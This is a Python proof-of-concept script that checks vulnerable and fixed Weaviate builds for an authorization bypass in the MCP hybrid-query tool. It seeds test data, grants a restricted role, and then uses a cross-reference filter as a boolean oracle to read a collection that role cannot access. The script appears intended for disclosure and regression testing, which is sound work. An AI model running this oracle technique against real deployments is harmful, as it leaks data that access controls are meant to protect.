#!/usr/bin/env python3
"""MCP hybrid cross-reference authorization-bypass probe for Weaviate.

Runs against two already-started Weaviate 1.41.1 / 1.41.2 instances.  It seeds
the same schema and data as admin, grants a restricted role (read_mcp +
read_data on MCPFilterMovie only), and then drives the MCP tool
`weaviate-query-hybrid` as that restricted principal.

The vulnerable build authorizes only the root collection, so a filter path
through MCPFilterMovie.hasAuthor -> MCPFilterAuthor.name lets the restricted
principal use the referenced collection as a boolean oracle.  The fixed build
authorizes every class on the filter path and refuses with HTTP 200 +
isError=true carrying an RBAC "forbidden ... read_data ... MCPFilterAuthor".
"""

import json
import os
import sys
import time
import urllib.error
import urllib.request

ADMIN_KEY = "admin-key"
VIEWER_KEY = "viewer-key"

MOVIE = "MCPFilterMovie"
AUTHOR = "MCPFilterAuthor"

VULN_URL = os.environ.get("VULN_URL", "http://weaviate-vuln:8080").rstrip("/")
FIXED_URL = os.environ.get("FIXED_URL", "http://weaviate-fixed:8080").rstrip("/")


def http_json(method, url, key=None, body=None, timeout=30):
    data = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(url, data=data, method=method)
    if body is not None:
        req.add_header("Content-Type", "application/json")
    if key:
        req.add_header("Authorization", "Bearer " + key)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            raw = resp.read().decode()
            status = resp.status
    except urllib.error.HTTPError as exc:
        raw = exc.read().decode()
        status = exc.code
    try:
        payload = json.loads(raw) if raw.strip() else None
    except json.JSONDecodeError:
        payload = raw
    return status, payload


def wait_ready(base, timeout=240):
    deadline = time.time() + timeout
    last = ""
    while time.time() < deadline:
        try:
            status, _ = http_json("GET", base + "/v1/.well-known/ready", timeout=5)
            if status == 200:
                status, meta = http_json("GET", base + "/v1/meta", ADMIN_KEY, timeout=5)
                if status == 200 and isinstance(meta, dict):
                    return meta.get("version") or meta.get("build_wv_version") or "unknown"
            last = "ready=%s meta=%s" % (status, meta if "meta" in locals() else "")
        except Exception as exc:  # connection refused while the server boots
            last = str(exc)
        time.sleep(1)
    raise RuntimeError("weaviate at %s not ready: %s" % (base, last))


def wait_status(base, method, path, key, want, body=None, timeout=120):
    deadline = time.time() + timeout
    last = None
    while time.time() < deadline:
        status, payload = http_json(method, base + path, key, body)
        if status in want:
            return status, payload
        last = (status, payload)
        time.sleep(0.5)
    raise RuntimeError("%s %s%s failed: %r" % (method, base, path, last))


def seed(base):
    # Fresh containers, but make the seed idempotent for repeated local runs.
    for cls in (MOVIE, AUTHOR):
        http_json("DELETE", base + "/v1/schema/" + cls, ADMIN_KEY)

    wait_status(base, "POST", "/v1/schema", ADMIN_KEY, (200, 201), {
        "class": AUTHOR,
        "vectorizer": "none",
        "properties": [{"name": "name", "dataType": ["text"]}],
    })
    wait_status(base, "POST", "/v1/schema", ADMIN_KEY, (200, 201), {
        "class": MOVIE,
        "vectorizer": "none",
        "properties": [
            {"name": "title", "dataType": ["text"]},
            {"name": "hasAuthor", "dataType": [AUTHOR]},
        ],
    })

    authors = {}
    for name in ("Frank Herbert", "Alice Smith"):
        status, obj = wait_status(base, "POST", "/v1/objects", ADMIN_KEY, (200, 201), {
            "class": AUTHOR,
            "properties": {"name": name},
        })
        authors[name] = obj["id"]

    for title, author in (("Dune", "Frank Herbert"), ("Other Film", "Alice Smith")):
        wait_status(base, "POST", "/v1/objects", ADMIN_KEY, (200, 201), {
            "class": MOVIE,
            "properties": {
                "title": title,
                "hasAuthor": [{
                    "beacon": "weaviate://localhost/%s/%s" % (AUTHOR, authors[author])
                }],
            },
        })

    role = {
        "name": "movie-reader",
        "permissions": [
            {"action": "read_mcp"},
            {"action": "read_collections", "collections": {"collection": "*"}},
            # Deliberately no read_data on AUTHOR: the restricted principal may
            # only read the root collection it filters on.
            {"action": "read_data", "data": {"collection": MOVIE}},
        ],
    }
    http_json("DELETE", base + "/v1/authz/roles/movie-reader", ADMIN_KEY)
    wait_status(base, "POST", "/v1/authz/roles", ADMIN_KEY, (200, 201), role)
    wait_status(base, "POST", "/v1/authz/users/viewer/assign", ADMIN_KEY, (200, 201), {
        "roles": ["movie-reader"],
        "userType": "db",
    })


def mcp_post(base, payload):
    req = urllib.request.Request(base + "/v1/mcp", data=json.dumps(payload).encode(), method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("Accept", "application/json, text/event-stream")
    req.add_header("Authorization", "Bearer " + VIEWER_KEY)
    try:
        with urllib.request.urlopen(req, timeout=60) as resp:
            body = resp.read().decode()
            ctype = resp.headers.get("Content-Type", "")
            status = resp.status
    except urllib.error.HTTPError as exc:
        body = exc.read().decode()
        ctype = exc.headers.get("Content-Type", "")
        status = exc.code

    messages = []
    if "text/event-stream" in ctype:
        for line in body.splitlines():
            if line.startswith("data:"):
                chunk = line[5:].strip()
                if chunk:
                    messages.append(json.loads(chunk))
    elif body.strip():
        messages.append(json.loads(body))
    return status, messages


def mcp_hybrid(base, arguments):
    init = {
        "jsonrpc": "2.0", "id": 1, "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "vulnz-poc", "version": "1"},
        },
    }
    status, _ = mcp_post(base, init)
    call = {
        "jsonrpc": "2.0", "id": 2, "method": "tools/call",
        "params": {"name": "weaviate-query-hybrid", "arguments": arguments},
    }
    status, messages = mcp_post(base, call)

    reply = next((m for m in messages if m.get("id") == 2), None)
    if reply is None:
        return {
            "http_status": status, "is_error": True,
            "text": "no JSON-RPC reply: %r" % (messages,), "titles": [],
        }

    if "error" in reply:
        err = reply["error"]
        return {
            "http_status": status, "is_error": True,
            "text": err.get("message", json.dumps(err)), "titles": [],
        }

    result = reply.get("result") or {}
    text = " ".join(
        part.get("text", "") for part in result.get("content", []) if isinstance(part, dict)
    )
    titles = []
    structured = result.get("structuredContent") or {}
    if isinstance(structured, dict):
        for item in structured.get("results") or []:
            if isinstance(item, dict) and "title" in item:
                titles.append(item["title"])
    return {
        "http_status": status,
        "is_error": bool(result.get("isError")),
        "text": text,
        "titles": sorted(titles),
    }


def probe(base):
    version = wait_ready(base)
    seed(base)

    movie_args = {
        "query": "Dune", "collection_name": MOVIE,
        "alpha": 0, "return_properties": ["title"],
    }
    plain_filter_args = {
        "query": "Dune", "collection_name": MOVIE,
        "alpha": 0, "return_properties": ["title"],
        "filters": {"path": ["title"], "operator": "Equal", "valueText": "Dune"},
    }

    def xref(author_name):
        return {
            "query": "Dune", "collection_name": MOVIE,
            "alpha": 0, "return_properties": ["title"],
            "filters": {
                "path": ["hasAuthor", AUTHOR, "name"],
                "operator": "Equal",
                "valueText": author_name,
            },
        }

    # Confirm the role binding is live before asserting the bypass.  A role
    # that has not propagated would deny even the root collection and make the
    # vulnerable run look safe.
    deadline = time.time() + 120
    control = None
    while time.time() < deadline:
        control = mcp_hybrid(base, movie_args)
        if not control["is_error"] and control["titles"] == ["Dune"]:
            break
        time.sleep(1)
    if control is None or control["is_error"] or control["titles"] != ["Dune"]:
        raise RuntimeError("restricted root read never became authorized on %s: %r" % (base, control))

    plain = mcp_hybrid(base, plain_filter_args)
    direct_author = mcp_hybrid(base, {
        "query": "Herbert", "collection_name": AUTHOR,
        "alpha": 0, "return_properties": ["name"],
    })
    hit = mcp_hybrid(base, xref("Frank Herbert"))
    miss = mcp_hybrid(base, xref("Alice Smith"))

    return {
        "version": version,
        "movie_control": control,
        "plain_filter": plain,
        "direct_author": direct_author,
        "xref_hit": hit,
        "xref_miss": miss,
    }


def show(label, observation):
    print("=== WEAVIATE %s ===" % label)
    for name in ("movie_control", "plain_filter", "direct_author", "xref_hit", "xref_miss"):
        r = observation[name]
        print("%-14s http=%s is_error=%s titles=%s text=%s" % (
            name, r["http_status"], r["is_error"], r["titles"], r["text"][:240],
        ))
    print()


def main():
    vuln = probe(VULN_URL)
    fixed = probe(FIXED_URL)

    show("%s (vulnerable)" % vuln["version"], vuln)
    show("%s (fixed)" % fixed["version"], fixed)

    print("===RESULT_JSON_BEGIN===")
    print(json.dumps({"vulnerable": vuln, "fixed": fixed}, sort_keys=True))
    print("===RESULT_JSON_END===")
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except Exception as exc:
        print("probe failed: %s" % exc, file=sys.stderr)
        print("===RESULT_JSON_BEGIN===")
        print(json.dumps({"error": str(exc)}, sort_keys=True))
        print("===RESULT_JSON_END===")
        sys.exit(2)
